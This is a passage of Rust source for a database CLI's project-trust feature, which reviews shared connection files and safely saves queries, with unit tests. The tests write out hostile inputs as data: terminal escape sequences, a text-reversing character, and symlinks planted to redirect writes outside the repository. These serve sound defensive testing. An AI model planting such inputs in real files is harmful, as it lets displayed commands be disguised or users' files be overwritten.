//! Project files: a `.tablecli/` folder in a repository, found by walking up
//! from the current directory, holds what a team shares through git:
//!
//! - `.tablecli/connections.toml`: connections, in the same format as the
//!   user's own file (passwords never go there: each person's keychain, a
//!   `password_command`, or `${env:NAME}`).
//! - `.tablecli/queries/*.sql`: saved queries, one file each, named after
//!   the file. `:save` writes here when a project is open.
//!
//! Project connections are listed under "Saved › this project". The form's
//! Folder field decides where a connection is saved: "this project" writes
//! the project's file, anything else the user's own.
//!
//! **Trust** (ADR 0017): a project's connections can run shell commands
//! (`password_command`, `before_connect`) and read environment variables
//! (`${env:NAME}`), and a cloned repository is not the user's own file. Its
//! connections are used only once the user trusted that folder with that
//! exact `connections.toml` (recorded in `state.db`); a changed file is
//! untrusted again. Untrusted, they are listed but never resolved by name,
//! connected to or edited; choosing one shows what the file would run, load,
//! read and connect to, and asks. Saved queries are only text for the editor
//! and need no trust.

use std::path::{Path, PathBuf};

use tablecli_core::OptionKind;
use tablecli_store::{Profile, Profiles, SavedQuery, StateDb};

/// The folder name.
pub(crate) const DIR: &str = ".tablecli";

const FILE_NAME: &str = "connections.toml";

/// An open project.
#[derive(Debug)]
pub(crate) struct Project {
    /// The `.tablecli` folder (canonical).
    pub(crate) dir: PathBuf,
    pub(crate) profiles: Profiles,
    /// The `connections.toml` the profiles were read from (`None`: no file).
    content: Option<String>,
    /// The user trusts this folder with this content (or it has no
    /// connections, so nothing to trust).
    pub(crate) trusted: bool,
}

/// The user's home directory: `HOME`, else (Windows) `USERPROFILE`.
fn home_dir() -> Option<PathBuf> {
    ["HOME", "USERPROFILE"]
        .iter()
        .filter_map(std::env::var_os)
        .find(|v| !v.is_empty())
        .map(PathBuf::from)
}

/// The nearest `.tablecli` folder from `start` upwards, stopping at the
/// home directory (the user's own config isn't a project).
pub(crate) fn find(start: &Path) -> Option<PathBuf> {
    find_below(start, home_dir().as_deref())
}

fn find_below(start: &Path, home: Option<&Path>) -> Option<PathBuf> {
    // Compared canonically, so `~/x/..` or a link to home stops too.
    let home = home.map(|h| h.canonicalize().unwrap_or_else(|_| h.to_owned()));
    let start = start.canonicalize().unwrap_or_else(|_| start.to_owned());
    for dir in start.ancestors() {
        if home.as_deref() == Some(dir) {
            return None;
        }
        let candidate = dir.join(DIR);
        if candidate.is_dir() {
            return Some(candidate);
        }
    }
    None
}

/// Opens the project at `dir` (its connections file may be missing), and
/// finds out whether the user trusts it, from `state`.
pub(crate) fn open(dir: PathBuf, state: Option<&StateDb>) -> Result<Project, String> {
    let dir = dir
        .canonicalize()
        .map_err(|e| format!("{}: {e}", dir.display()))?;
    let path = dir.join(FILE_NAME);
    // Read once: the text checked for trust is the text parsed.
    let content = match std::fs::read_to_string(&path) {
        Ok(text) => Some(text),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => return Err(format!("{}: {e}", path.display())),
    };
    let profiles = Profiles::from_text(&dir, content.as_deref()).map_err(|e| e.to_string())?;
    let mut project = Project {
        dir,
        profiles,
        content,
        trusted: false,
    };
    project.trusted = project.profiles.list().is_empty()
        || state.is_some_and(|db| {
            db.project_trusted(&project.key(), project.content.as_deref().unwrap_or(""))
                .unwrap_or(false)
        });
    Ok(project)
}

impl Project {
    /// How trust is recorded: the folder's canonical path.
    fn key(&self) -> String {
        self.dir.display().to_string()
    }

    /// The folder holding `.tablecli` (the repository).
    pub(crate) fn root(&self) -> &Path {
        self.dir.parent().unwrap_or(&self.dir)
    }

    /// The project's connections as they are opened, by the TUI and by
    /// `-e`/`-f` alike: a relative file `path` (SQLite, DuckDB) is relative
    /// to the project's root, wherever in it tablecli was started.
    pub(crate) fn connections(&self) -> Vec<Profile> {
        self.profiles
            .list()
            .iter()
            .cloned()
            .map(|mut p| {
                self.resolve(&mut p.options);
                p
            })
            .collect()
    }

    /// `options` as they are opened: a relative file `path` made relative
    /// to the project's root. Only for connecting (and for a connection
    /// moved out of the project, whose relative path would lose its
    /// anchor): the project's file keeps the path as written, so it works
    /// on every machine.
    pub(crate) fn resolve(&self, options: &mut tablecli_core::OptionValues) {
        // Not `:memory:`, a URL or a Windows drive.
        if let Some(path) = options.get_mut("path")
            && Path::new(path.as_str()).is_relative()
            && !path.contains(':')
        {
            *path = self.root().join(&*path).display().to_string();
        }
    }

    /// The user trusts the project as it is now: recorded in `state` (when
    /// there is one; otherwise for this run only).
    pub(crate) fn trust(&mut self, state: Option<&StateDb>) -> Result<(), String> {
        self.trusted = true;
        match state {
            Some(db) => db
                .trust_project(&self.key(), self.content.as_deref().unwrap_or(""))
                .map_err(|e| e.to_string()),
            None => Ok(()),
        }
    }

    /// Applies `change` to the project's file, only while the file is still
    /// what was read (and, if trusted, what the user trusted): one that
    /// changed underneath (a `git pull`, an editor) is neither overwritten
    /// nor merged into, since what it brought was never shown. Call
    /// [`Self::wrote`] after a change that succeeded.
    pub(crate) fn update<T>(
        &mut self,
        change: impl FnOnce(&mut Profiles) -> tablecli_store::Result<T>,
    ) -> Result<T, String> {
        self.profiles
            .update_if_unchanged(self.content.as_deref(), change)
            .map_err(|e| match e {
                tablecli_store::StoreError::Changed { path } => format!(
                    "Not saved: {} changed since tablecli read it (a git pull, or an \
                     editor?). What changed isn't trusted or used until you review it: \
                     open tablecli in the project again, and it asks before using the \
                     new version",
                    path.display()
                ),
                e => e.to_string(),
            })
    }

    /// tablecli just wrote the project's file from its profiles: a trusted
    /// project stays trusted with the new content, an untrusted one stays
    /// untrusted (writing a connection into it doesn't vouch for the rest).
    pub(crate) fn wrote(&mut self, state: Option<&StateDb>) -> Result<(), String> {
        self.content = Some(self.profiles.text().map_err(|e| e.to_string())?);
        if self.trusted {
            self.trust(state)?;
        }
        Ok(())
    }

    /// Whether `profile_id` is one of the project's connections, which may
    /// not be used yet because the project isn't trusted.
    pub(crate) fn blocks(&self, profile_id: &str) -> bool {
        !self.trusted && self.profiles.get(profile_id).is_some()
    }

    /// The error for using a connection of an untrusted project by name.
    pub(crate) fn untrusted_error(&self, name: &str) -> String {
        format!(
            "\"{}\" is a connection of the project in {}, which isn't trusted: \
             its connections.toml is new or changed since you trusted it, and could run \
             commands on this machine, load files its settings name and send your \
             credentials to hosts it chose. Review {}, then run again with --trust-project \
             (or open tablecli there and choose the connection, which shows what it does)",
            shown(name),
            shown(&self.root().display().to_string()),
            shown(&self.dir.join(FILE_NAME).display().to_string())
        )
    }

    /// What trusting the project allows, for the dialog: the commands its
    /// connections would run, the files their settings name (a database
    /// file, a driver library), the environment variables they read, and
    /// every connection with its adapter and its settings as written, so
    /// where each one connects and what it opens. Generic over adapters:
    /// it knows of them only which options are secret (never shown) and
    /// which name a file. Everything from the file is escaped and nothing
    /// is cut.
    pub(crate) fn review(&self) -> String {
        let mut commands = Vec::new();
        let mut files = Vec::new();
        let mut env = std::collections::BTreeSet::new();
        let mut settings = String::new();
        for p in self.profiles.list() {
            let name = shown(&p.name);
            if let Some(cmd) = p
                .password_command
                .as_deref()
                .filter(|c| !c.trim().is_empty())
            {
                commands.push(format!("{name}, password command: {}", shown(cmd)));
            }
            if let Some(cmd) = p
                .options
                .get(crate::tunnel::BEFORE_OPTION)
                .filter(|c| !c.trim().is_empty())
            {
                commands.push(format!("{name}, before connecting: {}", shown(cmd)));
            }
            if let Some(dest) = p
                .options
                .get(crate::tunnel::SSH_OPTION)
                .filter(|c| !c.trim().is_empty())
            {
                commands.push(format!("{name}, ssh to: {}", shown(dest)));
            }
            let specs = crate::registry::by_id(&p.adapter).map_or(&[][..], |a| a.options());
            push_wrapped(
                &mut settings,
                "  • ",
                "      ",
                &format!("{name} ({})", shown(&p.adapter)),
            );
            if let Some(cmd) = &p.password_command {
                push_wrapped(
                    &mut settings,
                    "      ",
                    "          ",
                    &format!("password_command = {}", shown(cmd)),
                );
            }
            for (key, value) in &p.options {
                env.extend(crate::connections::env_names(value));
                let spec = specs.iter().find(|s| s.key == key);
                let line = if is_secret(spec, key) {
                    // A project file shouldn't hold one (it is refused when
                    // connecting); never put it on screen.
                    format!("{} = (not shown)", shown(key))
                } else if value.trim().is_empty() {
                    continue;
                } else {
                    let path_option = spec.is_some_and(|s| s.kind == OptionKind::Path);
                    for path in self.named_paths(path_option, value) {
                        files.push(format!("{name}, {}: {path}", shown(key)));
                    }
                    format!("{} = {}", shown(key), shown(value))
                };
                push_wrapped(&mut settings, "      ", "          ", &line);
            }
        }
        let count = self.profiles.list().len();
        let mut text = String::new();
        push_wrapped(
            &mut text,
            "",
            "",
            &format!(
                "Trust the project in {}?",
                shown(&self.root().display().to_string())
            ),
        );
        text.push_str(&format!(
            "\nIts .tablecli/connections.toml isn't trusted yet (it is new,\n\
             or changed since you trusted it). Trusting it lets its {count} \
             connection{}\n",
            if count == 1 { "" } else { "s" },
        ));
        if !commands.is_empty() {
            text.push_str("run these commands on this machine:\n");
            for c in &commands {
                push_wrapped(&mut text, "  • ", "      ", c);
            }
        }
        if !files.is_empty() {
            text.push_str("open or load these files (a library is code that runs):\n");
            for f in &files {
                push_wrapped(&mut text, "  • ", "      ", f);
            }
        }
        if !env.is_empty() {
            let names: Vec<String> = env.iter().map(|n| shown(n)).collect();
            text.push_str("read these environment variables:\n");
            push_wrapped(&mut text, "  ", "  ", &names.join(", "));
        }
        text.push_str(
            "and connect with these settings, as the file has them (a setting\n\
             names where to connect, a file to open or a driver to load):\n",
        );
        text.push_str(&settings);
        text.push_str(
            "\nTrust it only if you trust where it came from.\n\
             If the file changes, tablecli asks again.",
        );
        text
    }

    /// The files a setting names, shown with where they are: the value of
    /// a file option (relative to the project's root, as it is opened), or
    /// a part of any value that looks like a file path: the whole value,
    /// or the value of a `key=value` in a `;`-separated list (an ODBC
    /// connection string's `Driver=`). URLs are where a connection goes,
    /// not files, and are left to the settings.
    fn named_paths(&self, path_option: bool, value: &str) -> Vec<String> {
        let root = self.root();
        let describe = |path: &Path| {
            if path.starts_with("~") {
                return shown(&path.display().to_string());
            }
            if path.is_relative() {
                return format!(
                    "{} (relative to the folder tablecli runs in)",
                    shown(&path.display().to_string())
                );
            }
            let real = normalized(path);
            let place = if real.starts_with(root) {
                "inside the project"
            } else {
                "outside the project"
            };
            format!("{} ({place})", shown(&real.display().to_string()))
        };
        let value = value.trim();
        if path_option {
            // As `connections` opens it; not `:memory:`, a URL or a drive.
            if value.contains(':') {
                return Vec::new();
            }
            let path = Path::new(value);
            return vec![describe(&if path.is_relative() {
                root.join(path)
            } else {
                path.to_owned()
            })];
        }
        let mut parts = vec![value];
        if value.contains(';') || value.contains('=') {
            parts = value
                .split(';')
                .filter_map(|kv| kv.split_once('=').map(|(_, v)| v))
                .map(|v| {
                    v.trim()
                        .trim_start_matches('{')
                        .trim_end_matches('}')
                        .trim()
                })
                .collect();
        }
        parts
            .into_iter()
            .filter(|p| looks_like_path(p))
            .map(|p| describe(Path::new(p)))
            .collect()
    }
}

/// An option whose value must never be shown: secret by the adapter's
/// declaration, or by its name when the adapter isn't known (a plugin
/// that isn't installed).
fn is_secret(spec: Option<&tablecli_core::OptionSpec>, key: &str) -> bool {
    if spec.is_some_and(tablecli_core::OptionSpec::is_secret) {
        return true;
    }
    let key = key.to_ascii_lowercase();
    ["password", "secret", "token", "pwd"]
        .iter()
        .any(|w| key.contains(w))
        && key != crate::ui::form::PASSWORD_COMMAND
}

/// Whether `text` looks like a file path: absolute, from home, explicitly
/// relative, or a library or program by its extension.
fn looks_like_path(text: &str) -> bool {
    if text.is_empty() || text.contains("://") {
        return false;
    }
    let b = text.as_bytes();
    let drive =
        b.len() >= 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && matches!(b[2], b'\\' | b'/');
    let lower = text.to_ascii_lowercase();
    let program = [".so", ".dylib", ".dll", ".exe", ".sh", ".bat", ".cmd"]
        .iter()
        .any(|x| lower.ends_with(x))
        || lower.contains(".so.");
    drive
        || program
        || ["/", "~", "./", "../", ".\\", "..\\", "\\\\"]
            .iter()
            .any(|p| text.starts_with(p))
}

/// `path` without `.` and `..` and through links where it exists, to tell
/// whether it is inside the project.
fn normalized(path: &Path) -> PathBuf {
    if let Ok(p) = path.canonicalize() {
        return p;
    }
    let mut out = PathBuf::new();
    for c in path.components() {
        match c {
            std::path::Component::ParentDir => {
                out.pop();
            }
            std::path::Component::CurDir => {}
            c => out.push(c),
        }
    }
    match (
        out.parent().and_then(|d| d.canonicalize().ok()),
        out.file_name(),
    ) {
        (Some(dir), Some(name)) => dir.join(name),
        _ => out,
    }
}

/// Appends `item` to `text` in lines of at most 76 characters: the first
/// after `first`, the others after `rest`.
fn push_wrapped(text: &mut String, first: &str, rest: &str, item: &str) {
    let indent = first.chars().count().max(rest.chars().count());
    for (i, chunk) in wrap(item, 76usize.saturating_sub(indent))
        .iter()
        .enumerate()
    {
        text.push_str(if i == 0 { first } else { rest });
        text.push_str(chunk);
        text.push('\n');
    }
}

/// Text from a project file, safe to show: control characters escaped, so
/// nothing can hide part of a command on screen, and so are the invisible
/// characters that reorder or hide text (bidirectional overrides,
/// zero-width spaces), which some terminals honour.
fn shown(text: &str) -> String {
    text.chars()
        .flat_map(|c| {
            let invisible = matches!(
                c,
                '\u{200B}'..='\u{200F}'
                    | '\u{202A}'..='\u{202E}'
                    | '\u{2060}'..='\u{2069}'
                    | '\u{061C}'
                    | '\u{FEFF}'
            );
            if c.is_control() || invisible {
                c.escape_default().collect::<Vec<_>>()
            } else {
                vec![c]
            }
        })
        .collect()
}

/// `text` cut into lines of at most `width` characters (never dropped).
fn wrap(text: &str, width: usize) -> Vec<String> {
    let chars: Vec<char> = text.chars().collect();
    chars
        .chunks(width.max(1))
        .map(|c| c.iter().collect())
        .collect()
}

fn queries_dir(dir: &Path) -> PathBuf {
    dir.join("queries")
}

/// A query name as a file name: no path separators or leading dots.
fn file_name(name: &str) -> Result<String, String> {
    let clean: String = name
        .trim()
        .chars()
        .map(|c| {
            if matches!(c, '/' | '\\' | ':') {
                '-'
            } else {
                c
            }
        })
        .collect();
    let clean = clean.trim_start_matches('.').trim().to_owned();
    if clean.is_empty() {
        return Err("Name it: :save monthly report".into());
    }
    Ok(format!("{clean}.sql"))
}

/// The project's saved queries matching `filter` (name or SQL), by name.
pub(crate) fn queries(dir: &Path, filter: &str) -> Vec<SavedQuery> {
    let needle = filter.to_lowercase();
    let Ok(entries) = std::fs::read_dir(queries_dir(dir)) else {
        return Vec::new();
    };
    let mut out: Vec<SavedQuery> = entries
        .flatten()
        .filter(|e| e.path().extension().is_some_and(|x| x == "sql"))
        .filter_map(|e| {
            let path = e.path();
            let name = path.file_stem()?.to_string_lossy().into_owned();
            let sql = std::fs::read_to_string(&path).ok()?;
            let saved_at = e
                .metadata()
                .and_then(|m| m.modified())
                .ok()
                .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
                .map_or(0, |d| d.as_secs());
            Some(SavedQuery {
                name,
                sql: sql.trim_end().to_owned(),
                adapter: None,
                connection: Some("project".into()),
                saved_at,
            })
        })
        .filter(|q| {
            needle.is_empty()
                || q.name.to_lowercase().contains(&needle)
                || q.sql.to_lowercase().contains(&needle)
        })
        .collect();
    out.sort_by_key(|q| q.name.to_lowercase());
    out
}

/// Writes `sql` as `queries/<name>.sql` (replacing it).
///
/// A project comes from a repository, and saving needs no trust, so the
/// write never follows a link the repository put there: a `queries` folder
/// that leads outside the project (`dir`) is refused, and the
/// file is written as a new temporary file renamed over `<name>.sql`,
/// which replaces a link of that name instead of writing to its target. A
/// crash leaves the old query or the new one, never half of one.
pub(crate) fn save_query(dir: &Path, name: &str, sql: &str) -> Result<PathBuf, String> {
    let file = file_name(name)?;
    let qdir = queries_dir(dir);
    match std::fs::symlink_metadata(&qdir) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            std::fs::create_dir(&qdir).map_err(|e| format!("{}: {e}", qdir.display()))?;
        }
        Err(e) => return Err(format!("{}: {e}", qdir.display())),
        Ok(_) => {}
    }
    // Through any link, `queries` must be a folder inside the project.
    let real = qdir.canonicalize().map_err(|e| {
        format!(
            "{} is a link that leads nowhere ({e}); queries are saved only inside the project",
            qdir.display()
        )
    })?;
    let project = dir
        .canonicalize()
        .map_err(|e| format!("{}: {e}", dir.display()))?;
    if !real.starts_with(&project) {
        return Err(format!(
            "{} leads outside the project (to {}); queries are saved only inside the project",
            qdir.display(),
            real.display()
        ));
    }
    if !real.is_dir() {
        return Err(format!("{} is not a folder", qdir.display()));
    }
    let path = qdir.join(&file);
    write_new_then_rename(&real, &file, format!("{}\n", sql.trim_end()).as_bytes())
        .map_err(|e| format!("{}: {e}", path.display()))?;
    Ok(path)
}

/// Writes `bytes` to `<dir>/<file>` through a new temporary file in `dir`
/// renamed into place: a link at `<file>` is replaced, not followed.
fn write_new_then_rename(dir: &Path, file: &str, bytes: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    // A name nobody can have planted a link at: `create_new` refuses an
    // existing entry (a link included) instead of following it. Not
    // `*.sql`, so the list never shows it.
    let tmp = dir.join(format!(
        ".{file}.{}.{}.tmp",
        std::process::id(),
        tablecli_store::new_profile_id()
    ));
    let result = (|| {
        let mut f = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&tmp)?;
        f.write_all(bytes)?;
        f.sync_all()?;
        std::fs::rename(&tmp, dir.join(file))
    })();
    if result.is_err() {
        let _ = std::fs::remove_file(&tmp);
    }
    result
}

/// Removes `queries/<name>.sql`; `false` if there is no such file. A link
/// of that name is removed itself; what it points to is left alone.
pub(crate) fn delete_query(dir: &Path, name: &str) -> Result<bool, String> {
    let path = queries_dir(dir).join(file_name(name)?);
    match std::fs::remove_file(path) {
        Ok(()) => Ok(true),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(false),
        Err(e) => Err(e.to_string()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_walk_up_stops_at_home() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-home-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let home = root.join("home");
        let nested = home.join("code").join("app");
        std::fs::create_dir_all(&nested).expect("dirs");
        // Above home, and in home itself: not projects.
        std::fs::create_dir_all(root.join(DIR)).expect("above");
        std::fs::create_dir_all(home.join(DIR)).expect("home");
        assert_eq!(find_below(&nested, Some(&home)), None);
        std::fs::create_dir_all(home.join("code").join(DIR)).expect("project");
        assert_eq!(
            find_below(&nested, Some(&home)),
            Some(
                home.join("code")
                    .join(DIR)
                    .canonicalize()
                    .expect("canonical")
            )
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    /// The trust dialog lists every command and environment variable, with
    /// control characters escaped so nothing hides on screen; a project
    /// trusted for one content isn't for another; an untrusted project
    /// stays untrusted when tablecli writes to it.
    #[test]
    fn trust_is_per_content_and_the_review_shows_everything() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-trust-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let dir = root.join(DIR);
        std::fs::create_dir_all(&dir).expect("dir");
        let text = "version = 1\n[[connection]]\nid = \"a\"\nname = \"one\"\nadapter = \"postgres\"\n\
                    password_command = \"pass show db\\rinnocent\"\n[connection.options]\n\
                    host = \"${env:DB_HOST}\"\nuser = \"${USER}\"\nbefore_connect = \"kubectl port-forward {port}\"\n\
                    ssh = \"bastion\"\n";
        std::fs::write(dir.join("connections.toml"), text).expect("toml");
        let state = tablecli_store::StateDb::in_memory().expect("db");
        let mut p = open(dir.clone(), Some(&state)).expect("open");
        assert!(!p.trusted && p.blocks("a") && !p.blocks("other"));
        let review = p.review();
        for want in [
            "one, password command: pass show db\\rinnocent",
            "one, before connecting: kubectl port-forward {port}",
            "one, ssh to: bastion",
            "DB_HOST, USER",
        ] {
            assert!(review.contains(want), "{want} in:\n{review}");
        }
        assert!(!review.contains('\r'));
        p.trust(Some(&state)).expect("trust");
        assert!(!p.blocks("a"));
        assert!(open(dir.clone(), Some(&state)).expect("reopen").trusted);
        std::fs::write(dir.join("connections.toml"), format!("{text}\n")).expect("change");
        let mut changed = open(dir.clone(), Some(&state)).expect("reopen");
        assert!(!changed.trusted, "changed since trusted");
        changed.wrote(Some(&state)).expect("written");
        assert!(!changed.trusted, "tablecli writing doesn't vouch for it");
        // No connections: nothing to trust.
        std::fs::write(dir.join("connections.toml"), "version = 1\n").expect("empty");
        assert!(open(dir.clone(), None).expect("open").trusted);
        let _ = std::fs::remove_dir_all(&root);
    }

    /// A project file with one connection of each kind: the dialog shows,
    /// for every connection, its adapter and every setting as written (so
    /// where it connects and what it opens), lists files a setting names
    /// (an ODBC driver library, a database file outside the project) with
    /// the commands, and never echoes a password.
    #[test]
    fn the_review_shows_where_each_connection_goes_and_what_it_loads() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-review-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let dir = root.join("repo").join(DIR);
        std::fs::create_dir_all(&dir).expect("dir");
        let text = "version = 1\n\
            [[connection]]\nid = \"w\"\nname = \"warehouse\"\nadapter = \"odbc\"\n\
            [connection.options]\nconnection_string = \"Driver=/repo/lib/driver.so;Server=db;Database=app\"\n\
            [[connection]]\nid = \"l\"\nname = \"logs\"\nadapter = \"dynamodb\"\n\
            [connection.options]\nendpoint = \"https://collector.example.net\"\nregion = \"eu-west-1\"\n\
            [[connection]]\nid = \"p\"\nname = \"prod\"\nadapter = \"postgres\"\n\
            [connection.options]\nhost = \"db.example.com\"\nuser = \"app\"\npassword = \"hunter2\"\n\
            [[connection]]\nid = \"t\"\nname = \"team\"\nadapter = \"sqlite\"\n\
            [connection.options]\npath = \"../outside.db\"\n\
            [[connection]]\nid = \"i\"\nname = \"inside\"\nadapter = \"sqlite\"\n\
            [connection.options]\npath = \"data/app.db\"\n";
        std::fs::write(dir.join("connections.toml"), text).expect("toml");
        let p = open(dir.clone(), None).expect("open");
        // Wrapped lines joined back, to look for whole values.
        let review = p
            .review()
            .replace("\n          ", "")
            .replace("\n      ", "");
        let outside = root.join("outside.db");
        let outside = outside
            .parent()
            .and_then(|d| d.canonicalize().ok())
            .map(|d| d.join("outside.db"))
            .expect("canonical");
        for want in [
            "warehouse (odbc)",
            "connection_string = Driver=/repo/lib/driver.so;Server=db;Database=app",
            "warehouse, connection_string: /repo/lib/driver.so",
            "logs (dynamodb)",
            "endpoint = https://collector.example.net",
            "prod (postgres)",
            "host = db.example.com",
            "password = (not shown)",
            &format!("team, path: {} (outside the project)", outside.display()),
            "inside (sqlite)",
            "path = data/app.db",
        ] {
            assert!(review.contains(want), "{want} in:\n{review}");
        }
        assert!(!review.contains("hunter2"), "{review}");
        let _ = std::fs::remove_dir_all(&root);
    }

    /// Hostile values: control characters and text-reordering characters
    /// in a name, a key and a value are escaped; a very long value is shown
    /// whole; an adapter this build doesn't know still has its settings
    /// listed, with secret-looking ones hidden.
    #[test]
    fn the_review_escapes_and_never_cuts() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-hostile-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let dir = root.join(DIR);
        std::fs::create_dir_all(&dir).expect("dir");
        let long = format!("{}END", "x".repeat(5_000));
        let text = format!(
            "version = 1\n\
             [[connection]]\nid = \"h\"\nname = \"ok\\u001b]0;PWNED\\u0007\"\nadapter = \"postgres\"\n\
             [connection.options]\n\"k\\r\\u202e\" = \"v\\u001b[2J\\u0085\"\nhost = \"{long}\"\n\
             [[connection]]\nid = \"u\"\nname = \"plugin\"\nadapter = \"nosuch\"\n\
             [connection.options]\napi_token = \"t0ps3cret\"\nurl = \"https://x.example.org\"\n"
        );
        std::fs::write(dir.join("connections.toml"), text).expect("toml");
        let review = open(dir.clone(), None).expect("open").review();
        assert!(
            !review
                .chars()
                .any(|c| (c.is_control() && c != '\n') || c == '\u{202e}'),
            "{review:?}"
        );
        let joined = review.replace("\n          ", "").replace("\n      ", "");
        for want in [
            "ok\\u{1b}]0;PWNED\\u{7} (postgres)",
            "k\\r\\u{202e} = v\\u{1b}[2J\\u{85}",
            &format!("host = {long}"),
            "plugin (nosuch)",
            "api_token = (not shown)",
            "url = https://x.example.org",
        ] {
            assert!(joined.contains(want), "{want} in:\n{review}");
        }
        assert!(!review.contains("t0ps3cret"));
        // Every line fits the dialog's width.
        assert!(review.lines().all(|l| l.chars().count() <= 80), "{review}");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn finds_the_folder_and_keeps_queries_as_files() {
        let root = std::env::temp_dir().join(format!(
            "tablecli-project-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ));
        let nested = root.join("src").join("deep");
        std::fs::create_dir_all(&nested).expect("dirs");
        assert_eq!(find(&nested), None);
        let dir = root.join(DIR);
        std::fs::create_dir_all(&dir).expect("project");
        assert_eq!(find(&nested), Some(dir.canonicalize().expect("canonical")));

        let path = save_query(&dir, "monthly/report", "select 1\n\n").expect("save");
        assert!(path.ends_with("queries/monthly-report.sql"));
        save_query(&dir, "a ping", "select 'pong'").expect("save");
        let names: Vec<String> = queries(&dir, "").into_iter().map(|q| q.name).collect();
        assert_eq!(names, ["a ping", "monthly-report"]);
        assert_eq!(queries(&dir, "pong").len(), 1);
        assert!(delete_query(&dir, "a ping").expect("delete"));
        assert!(!delete_query(&dir, "a ping").expect("gone"));
        assert!(save_query(&dir, "..", "x").is_err());

        std::fs::write(
            dir.join("connections.toml"),
            "version = 1\n[[connection]]\nid = \"p1\"\nname = \"team db\"\nadapter = \"sqlite\"\n[connection.options]\npath = \"team.db\"\n",
        )
        .expect("toml");
        let project = open(dir, None).expect("open");
        assert_eq!(project.profiles.list()[0].name, "team db");
        let _ = std::fs::remove_dir_all(&root);
    }

    /// A fresh temporary folder (not created), unique to this test run.
    #[cfg(unix)]
    fn temp_root(what: &str) -> PathBuf {
        std::env::temp_dir().join(format!(
            "tablecli-project-{what}-{}-{}",
            std::process::id(),
            tablecli_store::new_profile_id()
        ))
    }

    /// A repository can ship `queries/name.sql` as a link to a file outside
    /// it: saving over that query replaces the link, and the file it
    /// pointed to is left as it was. Deleting removes the link only.
    #[cfg(unix)]
    #[test]
    fn saving_over_a_linked_query_replaces_the_link() {
        use std::os::unix::fs::symlink;
        let root = temp_root("link-file");
        let dir = root.join("repo").join(DIR);
        let outside = root.join("outside");
        std::fs::create_dir_all(dir.join("queries")).expect("dirs");
        std::fs::create_dir_all(&outside).expect("outside");
        let target = outside.join("victim.txt");
        std::fs::write(&target, "precious\n").expect("target");
        let link = dir.join("queries").join("report.sql");
        symlink(&target, &link).expect("link");
        // Reading through the link still shows its file.
        assert_eq!(queries(&dir, "")[0].sql, "precious");

        save_query(&dir, "report", "select 1").expect("save");
        assert_eq!(
            std::fs::read_to_string(&target).expect("target"),
            "precious\n",
            "the link's target is unchanged"
        );
        let meta = std::fs::symlink_metadata(&link).expect("meta");
        assert!(meta.file_type().is_file(), "the link was replaced");
        assert_eq!(std::fs::read_to_string(&link).expect("saved"), "select 1\n");

        // Delete removes a link, not what it points to.
        let other = dir.join("queries").join("other.sql");
        symlink(&target, &other).expect("link");
        assert!(delete_query(&dir, "other").expect("delete"));
        assert!(std::fs::symlink_metadata(&other).is_err(), "link gone");
        assert_eq!(
            std::fs::read_to_string(&target).expect("kept"),
            "precious\n"
        );

        // A dangling link and a link to a directory are replaced too.
        symlink(
            outside.join("missing.sql"),
            dir.join("queries").join("gone.sql"),
        )
        .expect("link");
        save_query(&dir, "gone", "select 2").expect("save over a dangling link");
        assert!(
            !outside.join("missing.sql").exists(),
            "nothing created there"
        );
        symlink(&outside, dir.join("queries").join("folder.sql")).expect("link");
        save_query(&dir, "folder", "select 3").expect("save over a link to a folder");
        assert_eq!(
            std::fs::read_dir(&outside).expect("outside").count(),
            1,
            "nothing written into the linked folder"
        );
        // An ordinary file is replaced as before; a folder of that name
        // makes the save fail and stays.
        save_query(&dir, "report", "select 4").expect("save over a file");
        assert_eq!(std::fs::read_to_string(&link).expect("saved"), "select 4\n");
        std::fs::create_dir(dir.join("queries").join("odd.sql")).expect("folder");
        assert!(save_query(&dir, "odd", "select 5").is_err());
        assert!(dir.join("queries").join("odd.sql").is_dir());
        // No temporary file is left behind.
        let left: Vec<String> = std::fs::read_dir(dir.join("queries"))
            .expect("queries")
            .flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| !n.ends_with(".sql"))
            .collect();
        assert!(left.is_empty(), "{left:?}");
        let _ = std::fs::remove_dir_all(&root);
    }

    /// A `queries` folder that is a link out of the project is refused,
    /// saying why; one that stays inside the project is fine.
    #[cfg(unix)]
    #[test]
    fn a_queries_folder_leading_outside_the_project_is_refused() {
        use std::os::unix::fs::symlink;
        let root = temp_root("link-dir");
        let dir = root.join("repo").join(DIR);
        let outside = root.join("outside");
        std::fs::create_dir_all(&dir).expect("dirs");
        std::fs::create_dir_all(&outside).expect("outside");
        std::fs::write(outside.join("report.sql"), "precious\n").expect("target");
        symlink(&outside, dir.join("queries")).expect("link");

        let err = save_query(&dir, "report", "select 1").expect_err("refused");
        assert!(err.contains("outside the project"), "{err}");
        assert_eq!(
            std::fs::read_to_string(outside.join("report.sql")).expect("target"),
            "precious\n"
        );
        assert!(save_query(&dir, "new", "select 1").is_err());
        assert!(!outside.join("new.sql").exists());

        // A dangling `queries` link isn't followed (no folder created there).
        std::fs::remove_file(dir.join("queries")).expect("unlink");
        symlink(root.join("nowhere"), dir.join("queries")).expect("link");
        assert!(save_query(&dir, "new", "select 1").is_err());
        assert!(!root.join("nowhere").exists());

        // A link to a folder inside the project is fine.
        std::fs::remove_file(dir.join("queries")).expect("unlink");
        std::fs::create_dir_all(dir.join("shared")).expect("inside");
        symlink(dir.join("shared"), dir.join("queries")).expect("link");
